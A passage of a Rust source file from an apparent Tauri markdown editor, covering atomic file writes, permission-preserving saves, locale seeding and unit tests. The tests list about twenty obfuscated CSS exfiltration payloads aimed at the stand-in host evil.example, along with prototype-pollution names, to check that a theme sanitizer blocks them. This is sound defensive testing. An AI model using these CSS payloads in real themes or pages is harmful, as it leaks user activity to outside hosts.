  --accent: #3d3a33;
  --accent-2: #6b675e;
  --line: #d6d1c4;
  --cinnabar: #b3402a;
  --font-ui: "Space Mono", "Noto Sans TC", monospace;
  --font-edit: "Martian Mono", "Noto Sans TC", monospace;
  --font-preview: "Noto Sans TC", "PingFang TC", sans-serif;
}
"#),
        _ => return Err("Unknown built-in theme template".to_string()),
    };

    std::fs::create_dir_all(themes_dir).map_err(|e| e.to_string())?;

    // publish_new 從不刪除、寫入、截斷或改名既有的同名檔，已存在時回 AlreadyExists。
    match publish_new(themes_dir, filename, content.as_bytes()) {
        Ok(()) => Ok(()),
        Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
            Err(format!("Theme file '{filename}' already exists in themes directory"))
        }
        Err(e) => Err(e.to_string()),
    }
}

// 原子寫入共用的暫存檔序號。cargo test 在同一行程內平行呼叫時 pid 相同、時間也可能相同，
// 靠這個行程內遞增的序號保證暫存檔名不撞。
static TMP_SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

// 暫存檔放在目標的同一個目錄：hard_link 與 rename 都不能跨檔案系統，同目錄才保證可行。
// 檔名含 pid、時間與序號，只有本次呼叫知道。開頭的點讓它是隱藏檔；副檔名是 .tmp，
// 而 load_locales 只讀 .json、scan_custom_themes 只讀 .css，萬一殘留也不會被當成語言包或主題。
fn temp_path_for(dir: &std::path::Path, filename: &std::ffi::OsStr) -> PathBuf {
    let seq = TMP_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let pid = std::process::id();
    let mut name = std::ffi::OsString::from(".");
    name.push(filename);
    name.push(format!(".{pid}-{nanos}-{seq}.tmp"));
    dir.join(name)
}

// 在 dir 裡建一個本次呼叫私有的暫存檔，寫完整並 sync 到磁碟後回傳它的路徑。
// sync_all 放在發布之前：不然發布後斷電，目標檔名可能指向還沒落地的空內容。
fn write_temp_file(
    dir: &std::path::Path,
    filename: &std::ffi::OsStr,
    bytes: &[u8],
) -> std::io::Result<PathBuf> {
    let tmp = temp_path_for(dir, filename);

    // create_new 不覆寫任何既有檔。這裡的 AlreadyExists 代表暫存檔名撞到別的檔，不是
    // 「目標已存在」；改成 Other（訊息不變），呼叫端看到 AlreadyExists 就只會是發布那一步回的。
    let mut file = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(&tmp)
        .map_err(|e| {
            if e.kind() == std::io::ErrorKind::AlreadyExists {
                std::io::Error::other(e)
            } else {
                e
            }
        })?;

    // 之後所有清理都只刪 tmp：它是上面 create_new 剛建出來的，檔名含 pid、時間與序號，
    // 只有本次呼叫知道，不可能是使用者的檔。不刪的話會留下截斷的隱藏檔。
    // 刪除本身失敗不影響要回報的結果，一律忽略。
    if let Err(e) = file.write_all(bytes).and_then(|()| file.sync_all()) {
        drop(file);
        let _ = std::fs::remove_file(&tmp);
        return Err(e);
    }
    drop(file);
    Ok(tmp)
}

// 只在 dir/filename 不存在時，把 bytes 完整地發布成這個檔。目標已存在時回
// ErrorKind::AlreadyExists，目標一個位元組都不動。發布前內容已完整寫進暫存檔，
// 中途被 kill 只會留下隱藏 .tmp，目標檔名不會指向寫一半的內容。
//
// 整個函式對目標只做一次 hard_link，從不對它刪除、寫入、截斷或改名——就算有別的行程
// 在這段期間把使用者的檔放到目標，也不會被我們動到。
fn publish_new(dir: &std::path::Path, filename: &str, bytes: &[u8]) -> std::io::Result<()> {
    let tmp = write_temp_file(dir, std::ffi::OsStr::new(filename), bytes)?;

    // 用 hard_link 發布：link(2) 在目的地已存在時失敗（EEXIST）、不覆寫，而且
    // 「確認不存在＋建立」是同一個原子動作。rename 會直接覆寫既有的目標，不能用。
    let published = std::fs::hard_link(&tmp, dir.join(filename));
    // 發布成功時目標與 tmp 是同一個檔的兩個名字，刪 tmp 只移除暫存名、不影響目標；
    // 刪不掉只會留下一個隱藏 .tmp，不影響功能。
    let _ = std::fs::remove_file(&tmp);
    published
}

// 用 bytes 整份取代 path（不存在就建立）。讀者在任何時間點看到的只會是舊檔或完整的新檔：
// 內容先寫進同目錄的暫存檔並 sync，再用 rename 一次換上。這裡要的就是覆寫，
// 所以跟 publish_new 相反，用 rename 不用 hard_link。
fn replace_atomically(path: &std::path::Path, bytes: &[u8]) -> std::io::Result<()> {
    let (Some(dir), Some(filename)) = (path.parent(), path.file_name()) else {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "path has no parent directory or file name",
        ));
    };
    let tmp = write_temp_file(dir, filename, bytes)?;
    if let Err(e) = std::fs::rename(&tmp, path) {
        // 理由同 write_temp_file：tmp 只有本次呼叫知道，刪除失敗一律忽略。
        let _ = std::fs::remove_file(&tmp);
        return Err(e);
    }
    Ok(())
}

// ----- Markdown 存檔 -----
//
// 跟 replace_atomically 一樣是「寫暫存檔、sync、rename 換上」，但對象是使用者的檔，多了幾件
// replace_atomically 不該做的事：保留原檔的權限與延伸屬性、拒絕唯讀檔、不能換檔時退回直接寫入。

// 寫入與換檔兩步可以抽換，測試才能模擬磁碟滿或換檔被拒，不必真的塞滿磁碟。
struct SaveSteps<'a> {
    write: &'a dyn Fn(&mut std::fs::File, &[u8]) -> std::io::Result<()>,
    rename: &'a dyn Fn(&std::path::Path, &std::path::Path) -> std::io::Result<()>,
}

const SAVE_STEPS: SaveSteps<'static> = SaveSteps {
    write: &|file, bytes| {
        file.write_all(bytes)?;
        sync_to_disk(file)
    },
    rename: &|from, to| std::fs::rename(from, to),
};

enum ReplaceError {
    // 系統不准在這裡換檔（資料夾不讓建檔、換檔被拒）。原檔還沒被動過，可以改用直接寫入。
    Refused,
    // 其他失敗，例如空間不足。這時直接寫入會先清空原檔再失敗，不能退回。
    Failed(std::io::Error),
}

impl ReplaceError {
    // 只用在建暫存檔與換檔這兩步。寫入內容那一步的錯誤不論種類一律是 Failed。
    fn classify(e: std::io::Error) -> Self {
        if is_access_denied(&e) {
            Self::Refused
        } else {
            Self::Failed(e)
        }
    }
}

fn is_access_denied(e: &std::io::Error) -> bool {
    // Windows 上別的程式開著檔案時回 ERROR_SHARING_VIOLATION(32) 或 ERROR_LOCK_VIOLATION(33)，
    // std 沒把這兩個歸類成 PermissionDenied。
    e.kind() == std::io::ErrorKind::PermissionDenied
        || (cfg!(windows) && matches!(e.raw_os_error(), Some(32 | 33)))
}

// std 沒有提供的 macOS 系統函式，都在每個程式必定連結的 libSystem 裡，不需要新的 crate。
#[cfg(target_os = "macos")]
mod macos_sys {
    use std::ffi::{c_char, c_int, c_void};

    // <copyfile.h>：COPYFILE_ACL | COPYFILE_STAT | COPYFILE_XATTR
    pub const COPYFILE_METADATA: u32 = 0b111;
    // <sys/unistd.h>
    pub const DELETE_OK: c_int = 1 << 12;

    extern "C" {
        pub fn fcopyfile(from: c_int, to: c_int, state: *mut c_void, flags: u32) -> c_int;
        pub fn access(path: *const c_char, mode: c_int) -> c_int;
        pub fn fsync(fd: c_int) -> c_int;
    }
}

// async：存檔要等資料落到磁碟，不能在主執行緒上做。
//
// 權限範圍與 writeTextFile 相同：SafePathBuf 拒絕含 `..` 的路徑，再問同一個 fs scope。
// scope 只追一層 symlink，檔還不存在時只比字面路徑，所以解析出真正要寫的位置後再問一次，
// 連結才不能把寫入帶到範圍外。
#[tauri::command(async)]
fn save_markdown_file<R: tauri::Runtime>(
    app: tauri::AppHandle<R>,
    path: tauri::path::SafePathBuf,
    contents: String,
) -> Result<(), String> {
    let path: &std::path::Path = path.as_ref();
    let scope = app.fs_scope();
    let forbidden = || format!("forbidden path: {}", path.display());
    let failed = |e| format!("failed to save file at path: {} with error: {e}", path.display());

    if !scope.is_allowed(path) {
        return Err(forbidden());
    }
    let target = resolve_save_target(path).map_err(failed)?;
    if !scope.is_allowed(&target) {
        return Err(forbidden());
    }
    save_file(&target, contents.as_bytes(), &SAVE_STEPS).map_err(failed)
}

// 真正要寫的位置：symlink 追到底，資料夾也換成真實路徑。檔可以還不存在。
// 不解析的話，rename 會把 symlink 本身換成一般檔，它指向的檔反而沒更新。
fn resolve_save_target(path: &std::path::Path) -> std::io::Result<PathBuf> {
    let mut path = path.to_path_buf();
    // 繞圈的連結 canonicalize 自己會回錯；上限只防解析途中連結一直被改。
    for _ in 0..32 {
        match path.canonicalize() {
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            resolved => return resolved,
        }
        let (Some(dir), Some(name)) = (path.parent(), path.file_name()) else {
            return Err(std::io::ErrorKind::InvalidInput.into());
        };
        match std::fs::read_link(&path) {
            // 指向還不存在的檔。相對連結以連結所在的資料夾為準；絕對連結 join 後就是它自己。
            Ok(points_to) => path = dir.join(points_to),
            Err(_) => return Ok(dir.canonicalize()?.join(name)),
        }
    }
    Err(std::io::Error::other("too many levels of symbolic links"))
}

// target 必須是 resolve_save_target 的結果。
fn save_file(target: &std::path::Path, bytes: &[u8], steps: &SaveSteps) -> std::io::Result<()> {
    let exists = match std::fs::metadata(target) {
        // 具名管道、裝置之類沒有「換檔」可言；資料夾則會在這裡開檔失敗。
        Ok(meta) if !meta.is_file() => return write_in_place(target, bytes),
        Ok(_) => {
            // rename 只看資料夾的權限，不先確認原檔可寫，唯讀檔會被悄悄蓋掉。只開不寫，不動內容。
            std::fs::OpenOptions::new().write(true).open(target)?;
            true
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => false,
        Err(e) => return Err(e),
    };
    match replace_file(target, exists, bytes, steps) {
        Ok(()) => Ok(()),
        Err(ReplaceError::Refused) => write_in_place(target, bytes),
        Err(ReplaceError::Failed(e)) => Err(e),
    }
}

// 先清空再寫，中途失敗會毀掉原檔。只在系統不准換檔時使用，不然那些檔會變成存不了。
fn write_in_place(target: &std::path::Path, bytes: &[u8]) -> std::io::Result<()> {
    std::fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .open(target)?
        .write_all(bytes)
}

fn replace_file(
    target: &std::path::Path,
    exists: bool,
    bytes: &[u8],
    steps: &SaveSteps,
) -> Result<(), ReplaceError> {
    let Some(dir) = target.parent() else {
        return Err(ReplaceError::Failed(std::io::ErrorKind::InvalidInput.into()));
    };
    // 不用原檔名組暫存檔名：檔名已接近上限時，加上前後綴就建不出來。
    let tmp = temp_path_for(dir, std::ffi::OsStr::new("plume-save"));
    let mut file =
        create_save_temp(&tmp, exists.then_some(target)).map_err(ReplaceError::classify)?;

    let written = (steps.write)(&mut file, bytes);
    drop(file);
    let result = written
        .map_err(ReplaceError::Failed)
        .and_then(|()| (steps.rename)(&tmp, target).map_err(ReplaceError::classify));
    if result.is_err() {
        // 理由同 write_temp_file：tmp 只有本次呼叫知道，刪除失敗一律忽略。
        let _ = std::fs::remove_file(&tmp);
    }
    result
}

// 建一個空的暫存檔。有原檔時先把它的權限與延伸屬性搬過來，之後才寫內容，
// 私人檔案的內容才不會有一段時間用較寬的權限躺在磁碟上。
#[cfg(unix)]
fn create_save_temp(
    tmp: &std::path::Path,
    original: Option<&std::path::Path>,
) -> std::io::Result<std::fs::File> {
    use std::os::unix::fs::OpenOptionsExt;

    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    let Some(original) = original else {
        return options.open(tmp);
    };
    #[cfg(target_os = "macos")]
    ensure_replaceable(original)?;
    let file = options.mode(0o600).open(tmp)?;
    if let Err(e) = carry_over_metadata(original, &file) {
        drop(file);
        let _ = std::fs::remove_file(tmp);
        return Err(e);
    }
    Ok(file)
}

// ACL 可以禁止刪除一個檔，這種檔換不掉。要在建暫存檔之前就知道：那條 ACL 搬過去之後，
// 連暫存檔都會刪不掉。
#[cfg(target_os = "macos")]
fn ensure_replaceable(original: &std::path::Path) -> std::io::Result<()> {
    use std::os::unix::ffi::OsStrExt;

    let path = std::ffi::CString::new(original.as_os_str().as_bytes())?;
    // SAFETY：path 是以 NUL 結尾、呼叫期間都有效的字串。
    if unsafe { macos_sys::access(path.as_ptr(), macos_sys::DELETE_OK) } != 0 {
        let e = std::io::Error::last_os_error();
        // 其他錯誤代表檔案系統答不出來，交給後面真正的換檔判定。
        if is_access_denied(&e) {
            return Err(e);
        }
    }
    Ok(())
}

// 擁有者無法保留（一般使用者不能把檔送給別人），存檔後會變成存檔的人。
#[cfg(unix)]
fn carry_over_metadata(original: &std::path::Path, tmp: &std::fs::File) -> std::io::Result<()> {
    use std::os::unix::fs::{fchown, MetadataExt};

    let source = std::fs::File::open(original)?;
    let before = source.metadata()?;

    #[cfg(target_os = "macos")]
    {
        use std::os::{fd::AsRawFd, macos::fs::FileTimesExt};

        // 不用 std::fs::copy：它在 APFS 上走 clonefile，不會帶 ACL，還會多抄一份內容。
        // 回傳值刻意不看：有的檔案系統不支援其中幾項，不該因此存不了；權限在下面另外確認。
        // SAFETY：兩個 fd 在呼叫期間都開著；state 依文件可以是 NULL。
        unsafe {
            macos_sys::fcopyfile(
                source.as_raw_fd(),
                tmp.as_raw_fd(),
                std::ptr::null_mut(),
                macos_sys::COPYFILE_METADATA,
            );
        }
        // fcopyfile 連修改時間都帶過來，要改回現在；建立日期則不保證帶到，補上。
        let mut times = std::fs::FileTimes::new().set_modified(std::time::SystemTime::now());
        if let Ok(created) = before.created() {
            times = times.set_created(created);
        }
        let _ = tmp.set_times(times);
    }

    // 群組換不回來、而群組的權限又跟其他人不同時，換檔會把權限給錯人。
    let group_matters = (before.mode() >> 3) & 0o7 != before.mode() & 0o7;
    if tmp.metadata()?.gid() != before.gid()
        && fchown(tmp, None, Some(before.gid())).is_err()
        && group_matters
    {
        return Err(std::io::ErrorKind::PermissionDenied.into());
    }
    if tmp.metadata()?.mode() != before.mode() {
        // 權限搬不過去就算不能換檔，不然私人檔案可能變成別人看得到。
        tmp.set_permissions(before.permissions())
            .map_err(|_| std::io::Error::from(std::io::ErrorKind::PermissionDenied))?;
    }
    Ok(())
}

// Windows：std::fs::copy 用 CopyFileExW，會帶上隱藏等屬性與替代資料流，然後清空、寫新內容。
// 它不帶 ACL，換檔後的權限改由資料夾繼承而來。
#[cfg(windows)]
fn create_save_temp(
    tmp: &std::path::Path,
    original: Option<&std::path::Path>,
) -> std::io::Result<std::fs::File> {
    use std::os::windows::fs::FileTimesExt;

    let Some(original) = original else {
        return std::fs::OpenOptions::new().write(true).create_new(true).open(tmp);
    };
    let copied = std::fs::copy(original, tmp).and_then(|_| {
        let file = std::fs::OpenOptions::new().write(true).open(tmp)?;
        file.set_len(0)?;
        let mut times = std::fs::FileTimes::new().set_modified(std::time::SystemTime::now());
        if let Ok(created) = std::fs::metadata(original).and_then(|m| m.created()) {
            times = times.set_created(created);
        }
        let _ = file.set_times(times);
        Ok(file)
    });
    if copied.is_err() {
        let _ = std::fs::remove_file(tmp);
    }
    copied
}

// 有些網路磁碟不支援 sync。舊的存檔方式從不 sync，不能因為多了這一步就讓那些檔存不了，
// 所以「不支援」不算失敗；空間不足、I/O 錯誤照樣回報。
fn sync_to_disk(file: &std::fs::File) -> std::io::Result<()> {
    let result = file.sync_all();
    // macOS 的 sync_all 用 F_FULLFSYNC，只有 APFS、HFS+、FAT、UDF 有實作，其他的退到一般的 fsync。
    #[cfg(target_os = "macos")]
    let result = match result {
        Err(e) if is_sync_unsupported(&e) => {
            use std::os::fd::AsRawFd;
            // SAFETY：fd 在呼叫期間開著。
            match unsafe { macos_sys::fsync(file.as_raw_fd()) } {
                0 => Ok(()),
                _ => Err(std::io::Error::last_os_error()),
            }
        }
        result => result,
    };
    match result {
        Err(e) if is_sync_unsupported(&e) => Ok(()),
        result => result,
    }
}

fn is_sync_unsupported(e: &std::io::Error) -> bool {
    // Windows：ERROR_INVALID_FUNCTION、ERROR_NOT_SUPPORTED；macOS：EINVAL、ENOTTY、ENOTSUP。
    let codes: &[i32] = if cfg!(windows) { &[1, 50] } else { &[22, 25, 45] };
    e.kind() == std::io::ErrorKind::Unsupported
        || e.raw_os_error().is_some_and(|code| codes.contains(&code))
}

// 把 seeds 裡缺的檔種進 dir，回傳每一份失敗的「檔名: 原因」。逐份獨立，一份失敗不擋其他份。
// 不依賴 AppHandle，方便單元測試。
//
// 用 publish_new 而不是直接寫：直接寫到一半被 kill 會留下截斷檔，而下面的 exists()
// 會讓它永遠不再重種。
fn seed_missing(dir: &std::path::Path, seeds: &[(&str, &str)]) -> Vec<String> {
    let mut errors = Vec::new();
    for &(filename, content) in seeds {
        // 快速路徑：絕大多數啟動時種子都已存在，不必每次建一個暫存檔再被 hard_link 拒絕。
        // 真正保證「不覆寫使用者的檔」的是 publish_new，不是這個檢查。
        if dir.join(filename).exists() {
            continue;
        }
        match publish_new(dir, filename, content.as_bytes()) {
            Ok(()) => {}
            // exists() 之後才被放進來的檔：照樣是使用者的，算跳過不算失敗。
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {}
            Err(e) => errors.push(format!("{filename}: {e}")),
        }
    }
    errors
}

#[cfg_attr(mobile, tauri::mobile_entry_point)]
pub fn run() {
    let app = tauri::Builder::default()
        .plugin(tauri_plugin_dialog::init())
        .plugin(tauri_plugin_fs::init())
        .plugin(tauri_plugin_store::Builder::new().build())
        .plugin(tauri_plugin_persisted_scope::init())
        .plugin(tauri_plugin_opener::init())
        .manage(OpenedUrls(Mutex::new(None)))
        .manage(ApprovedRoots(Mutex::new(HashSet::new())))
        .invoke_handler(tauri::generate_handler![
            grant_scope,
            get_opened_urls,
            list_codex_files,
            pick_codex_root,
            load_locales,
            open_locales_dir,
            delete_codex_folder,
            load_custom_themes,
            open_themes_dir,
            import_theme_file,
            copy_builtin_theme_template,
            save_markdown_file
        ])
        .build(tauri::generate_context!())
        .expect("error while building tauri application");

    // 啟動載入持久化的冊白名單（決策 50；fail-safe 回空集合，不阻斷啟動）。
    {
        let loaded = load_approved_roots(app.handle());
        *app.state::<ApprovedRoots>().0.lock().unwrap() = loaded;
    }

    // Windows: file path comes as CLI argument (RunEvent::Opened is macOS-only)
    #[cfg(target_os = "windows")]
    {
        if let Some(path_str) = std::env::args().nth(1) {
            let path = PathBuf::from(&path_str);
            if is_markdown(&path) {
                if let Ok(url) = tauri::Url::from_file_path(&path) {
                    app.state::<OpenedUrls>().0.lock().unwrap().replace(vec![url]);
                }
            }
        }
    }

    app.run(|app_handle, event| {
        #[cfg(any(target_os = "macos", target_os = "ios", target_os = "android"))]
        if let tauri::RunEvent::Opened { urls } = event {
            let md_urls: Vec<tauri::Url> = urls
                .into_iter()
                .filter(|url| {
                    url.to_file_path()
                        .ok()
                        .map(|p| is_markdown(&p))
                        .unwrap_or(false)
                })
                .collect();
            if md_urls.is_empty() {
                return;
            }
            let paths: Vec<String> = md_urls
                .iter()
                .filter_map(|url| url.to_file_path().ok())
                .map(|p| p.to_string_lossy().into_owned())
                .collect();
            app_handle
                .state::<OpenedUrls>()
                .0
                .lock()
                .unwrap()
                .replace(md_urls);
            let _ = app_handle.emit("file-open", &paths);
        }
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    // 漏一份 SEEDS，新使用者就永遠拿不到那個語言的種子檔，而且沒有任何錯誤訊號。
    // 對真實目錄做雙向斷言——先前這條守在 TS 側 grep lib.rs 原始碼，擋不住把檔名
    // 改成 "ja.json.disabled"（字串仍在）或用區塊註解包住整張表。
    #[test]
    fn seeds_cover_every_locale_file() {
        let dir = concat!(env!("CARGO_MANIFEST_DIR"), "/../locales");
        let mut on_disk: Vec<String> = std::fs::read_dir(dir)
            .expect("locales dir should exist")
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|name| name.ends_with(".json"))
            .collect();
        on_disk.sort();

        let mut seeded: Vec<String> = SEEDS.iter().map(|(name, _)| name.to_string()).collect();
        seeded.sort();

        assert_eq!(seeded, on_disk, "SEEDS 與 locales/ 目錄不同步");
    }

    // include_str! 只保證檔案存在，不保證內容是合法 JSON。種下壞檔的話 load_locales
    // 的讀取端會 serde 解析失敗然後靜默 skip，而 exists() 讓它永遠不再重種。
    #[test]
    fn seeded_content_parses_as_json() {
        for (name, content) in SEEDS {
            serde_json::from_str::<serde_json::Value>(content)
                .unwrap_or_else(|e| panic!("{name} 不是合法 JSON: {e}"));
        }
    }

    // 檔名會成為前端 allLocales 的 key，`__proto__.json` 能穿到 Object.prototype。
    #[test]
    fn rejects_prototype_polluting_locale_names() {
        for bad in ["__proto__", "constructor", "prototype"] {
            assert!(is_unsafe_locale_key(bad), "{bad} 應被擋下");
        }
        for good in ["zh_Hant", "en", "zh_Hans", "ja", "ko"] {
            assert!(!is_unsafe_locale_key(good), "{good} 不該被擋");
        }
    }

    // 每一條都是實測確認過會發出真實外連請求的形式（2026-07-26 取證，
    // 瀏覽器引擎 + 本地 server 收證）。CSP 的 img-src 含萬用 `https:`，擋不住這些。
    #[test]
    fn rejects_proven_exfiltration_payloads() {
        let payloads = [
            // 直接形式
            r#"@import "https://evil.example/x.css";"#,
            r#"body { background: url("https://evil.example/leak.png"); }"#,
            r#"body { background: url(//evil.example/leak.png); }"#,
            // 註解前綴讓 @import 躲過行首比對
            r#"/*x*/@import "https://evil.example/x.css";"#,
            r#"/*a*/ @import "https://evil.example/x.css";"#,
            // escape 偽裝 url()
            r#"body { background: \75 rl("https://evil.example/leak.png"); }"#,
            // 二階 escape：解一次得 \75 rl(，瀏覽器自己會再解一次
            r#"body { background: \5c 75 rl(https://evil.example/leak.png); }"#,
            r#"@\69mport "https:\2f\2fevil.example/hack.css";"#,
            // image-set 系列不含 "url(" 字面
            r#"body { background-image: image-set("https://evil.example/is.png" 1x); }"#,
            r#"body { background-image: -webkit-image-set("https://evil.example/w.png" 1x); }"#,
            r#"body { background-image: image-set("//evil.example/x.png" 1x); }"#,
            // WHATWG special scheme：斜線數量寬鬆，1 個甚至 0 個都會解析成 host
            r#"body{background-image:-webkit-image-set("https:/evil.example/w.png" 1x)}"#,
            r#"body{background-image:image-set("https:evil.example/w.png" 1x)}"#,
            // 引號脫序：\22 解成裸引號後，舊實作的字串邊界全亂
            r#"body { content: "\22"; background-image: image-set("https://evil.example/y.png"); }"#,
            // 未閉合引號，連 escape 技巧都不需要
            "a{content:\"oops}\nb{background:url(\"https://evil.example/x.png\")}",
            // data: 掩護後夾帶
            r#"body { background: url("data:image/png;base64,AA"), url("https://evil.example/x.png"); }"#,
            r#"body { background-image: image-set("data:image/png;base64,AA" 1x, "https://evil.example/x.png" 2x); }"#,
            // 其他載入函式
            r#"@font-face { font-family: x; src: url("https://evil.example/f.woff2"); }"#,
            r#"body { background-image: cross-fade(url("https://evil.example/a.png"), url(b.png)); }"#,
        ];
        for payload in payloads {
            let out = sanitize_theme_css(payload);
            assert!(
                !out.contains("evil.example"),
                "payload 未被擋下:\n  輸入: {payload}\n  輸出: {out}"
            );
        }
    }

    // 新實作不改寫乾淨的 CSS——這正是舊版就地改寫做不到的（它會把
    // content: "a\22 b" 毀成 content: "a"b"）。斷言原文全等，不是「包含某片段」。
    #[test]
    fn passes_legitimate_css_through_untouched() {
        let cases = [
            r#"html[data-theme="x"] { --bg: #0d1b1e; --fg: #e0ece4; }"#,
            r#"html { --font-ui: "JetBrains Mono", ui-monospace, monospace; }"#,
            "body { background: radial-gradient(1.5px 1.5px at 70% 8%, rgba(78,204,163,0.35), transparent 60%), var(--bg); }",
            r#"body { background: url("data:image/svg+xml;base64,PHN2Zy8+"); }"#,
            // 合法 escape：舊版會破壞語法，新版原樣保留
            r#"body { content: "a\22 b"; }"#,
            "/* Theme Name: 翠綠森林 */\nhtml { --bg: #000; }",
            // 相對路徑不構成外連（CSP default-src 'self' 侷限）
            r#"body { background: url("bg.png"); }"#,
        ];
        for css in cases {
            assert_eq!(sanitize_theme_css(css), css, "合法 CSS 被改動或拒絕");
        }
    }

    // inline SVG data: URI 內含 xmlns='http://www.w3.org/2000/svg'，是 SVG 規範
    // 強制要求的字面，不是外連。內建 Office 97 主題就是這個形式——若誤判，
    // 整個主題會變空白。
    #[test]
    fn does_not_reject_inline_svg_namespace() {
        let css = "body { background-image: url(\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16'%3E%3C/svg%3E\"); }";
        assert_eq!(sanitize_theme_css(css), css);
    }

    // 內建模板是使用者「複製為範本」的起點，必須原樣通過。
    #[test]
    fn builtin_templates_pass_through_unchanged() {
        for (name, template) in [
            ("emerald", TEMPLATE_EMERALD_FOREST),
            ("nordic", TEMPLATE_NORDIC_FROST),
            ("office97", TEMPLATE_OFFICE_97),
        ] {
            assert_eq!(
                sanitize_theme_css(template),
                template,
                "{name} 被 sanitizer 改動或拒絕"
            );
        }
    }

    #[test]
    fn theme_name_survives_comment_stripping() {
        // parse_theme_name 讀原始檔（非淨化後），此測試確認兩者職責未混淆
        let raw = "/* Theme Name: 翠綠森林 */\nhtml { --bg: #000; }";
        assert_eq!(parse_theme_name(raw, "fallback"), "翠綠森林");
    }

    #[test]
    fn escape_decoding_reaches_fixpoint() {
        // \5c 5c 75 → 連續解碼後仍應收斂，不可無限迴圈或提早放棄
        let nested = r#"body { background: \5c 5c 75 rl(https://evil.example/x.png); }"#;
        assert!(!sanitize_theme_css(nested).contains("evil.example"));
    }

    // cargo test 預設平行跑，每個測試要有自己的暫存目錄；名稱帶 pid 避免與同機其他
    // 測試行程互撞。上次中途 panic 留下的殘骸先清掉，確保從乾淨狀態開始。
    fn fresh_test_dir(test_name: &str) -> PathBuf {
        let pid = std::process::id();
        let dir = std::env::temp_dir().join(format!("plume-test-{test_name}-{pid}"));
        let _ = std::fs::remove_dir_all(&dir);
        dir
    }

    // 列出目錄下所有檔名（排序後），用來斷言「剛好只有這些檔」——
    // 暫存檔沒清掉時，這裡會多出一個 .tmp。
    fn list_file_names(dir: &std::path::Path) -> Vec<String> {
        let mut names: Vec<String> = std::fs::read_dir(dir)
            .unwrap_or_else(|e| panic!("讀不到目錄 {}: {e}", dir.display()))
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        names
    }

    // 發布步驟的「不覆寫」整個建立在這個系統行為上：hard_link 遇到既有的目的地必須失敗、
    // 回 AlreadyExists，而且不動目的地的內容。這條證明的是本機 TMPDIR 所在檔案系統的行為，
    // 換平台時它會先紅；但它驗不到 themes 目錄實際所在的檔案系統。不支援 hard link 的
    // 檔案系統上，複製範本會一律回 Err，這是已知限制。
    #[test]
    fn hard_link_refuses_existing_destination() {
        let base = fresh_test_dir("hard_link_refuses_existing_destination");
        std::fs::create_dir_all(&base).unwrap();
        let a = base.join("a");
        let b = base.join("b");
        std::fs::write(&a, "A").unwrap();
        std::fs::write(&b, "B").unwrap();

        let result = std::fs::hard_link(&a, &b);
        let b_after = std::fs::read_to_string(&b).unwrap();
        let _ = std::fs::remove_dir_all(&base);

        let err = result.expect_err("目的地已存在時 hard_link 應失敗");
        assert_eq!(err.kind(), std::io::ErrorKind::AlreadyExists, "錯誤種類不對: {err}");
        assert_eq!(b_after, "B", "hard_link 改動了既有的目的地");
    }

    // 範本的 selector 必須等於檔名去掉 .css：load_custom_themes 用 file stem 當主題 id，
    // 兩者對不上，套用主題時 CSS 一條都不會命中。也確認 themes 目錄不存在時會自己建。
    #[test]
    fn builtin_template_writes_into_missing_dir() {
        let base = fresh_test_dir("builtin_template_writes_into_missing_dir");
        let themes_dir = base.join("themes");
        for id in ["vol-de-nuit", "inkstone"] {
            assert_eq!(write_builtin_theme_template(&themes_dir, id), Ok(()), "{id} 寫入失敗");
            let path = themes_dir.join(format!("{id}-custom.css"));
            let written = std::fs::read_to_string(&path)
                .unwrap_or_else(|e| panic!("{id} 的範本檔沒寫出來: {e}"));
            let selector = format!(r#"html[data-theme="{id}-custom"]"#);
            assert!(written.contains(&selector), "{id} 範本的 selector 與檔名不符");
        }
        assert_eq!(
            list_file_names(&themes_dir),
            ["inkstone-custom.css", "vol-de-nuit-custom.css"],
            "themes 目錄有多餘的檔（暫存檔沒清掉？）"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    // 使用者改過的自訂主題被「複製為範本」整份蓋掉是資料遺失，而且沒有任何提示。
    // 斷言內容全等而非 contains：部分覆寫或附加都算失守。
    #[test]
    fn builtin_template_does_not_overwrite_existing_file() {
        let base = fresh_test_dir("builtin_template_does_not_overwrite_existing_file");
        let themes_dir = base.join("themes");
        std::fs::create_dir_all(&themes_dir).unwrap();
        let target = themes_dir.join("vol-de-nuit-custom.css");
        let user_css = "/* Theme Name: 我改過的暗夜 */\nhtml[data-theme=\"vol-de-nuit-custom\"] { --bg: #123456; }\n";
        std::fs::write(&target, user_css).unwrap();

        let result = write_builtin_theme_template(&themes_dir, "vol-de-nuit");
        let err = result.expect_err("既有檔案時應回 Err");
        assert!(err.contains("already exists"), "錯誤訊息不對: {err}");
        assert_eq!(std::fs::read_to_string(&target).unwrap(), user_css, "使用者的檔案被改動");
        assert_eq!(
            list_file_names(&themes_dir),
            ["vol-de-nuit-custom.css"],
            "themes 目錄有多餘的檔（暫存檔沒清掉？）"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    // 舊版用 `let _ =` 吞掉寫入錯誤，寫失敗照樣回 Ok，前端以為複製成功卻找不到檔案。
    #[test]
    fn builtin_template_reports_write_failure() {
        let base = fresh_test_dir("builtin_template_reports_write_failure");
        std::fs::create_dir_all(&base).unwrap();
        let not_a_dir = base.join("themes");
        std::fs::write(&not_a_dir, "i am a file, not a directory").unwrap();

        assert!(
            write_builtin_theme_template(&not_a_dir, "vol-de-nuit").is_err(),
            "themes_dir 是一般檔案時應回 Err"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    // theme_id 來自前端 IPC 參數，不可信。未知 id 必須在碰檔案系統之前就被擋下，
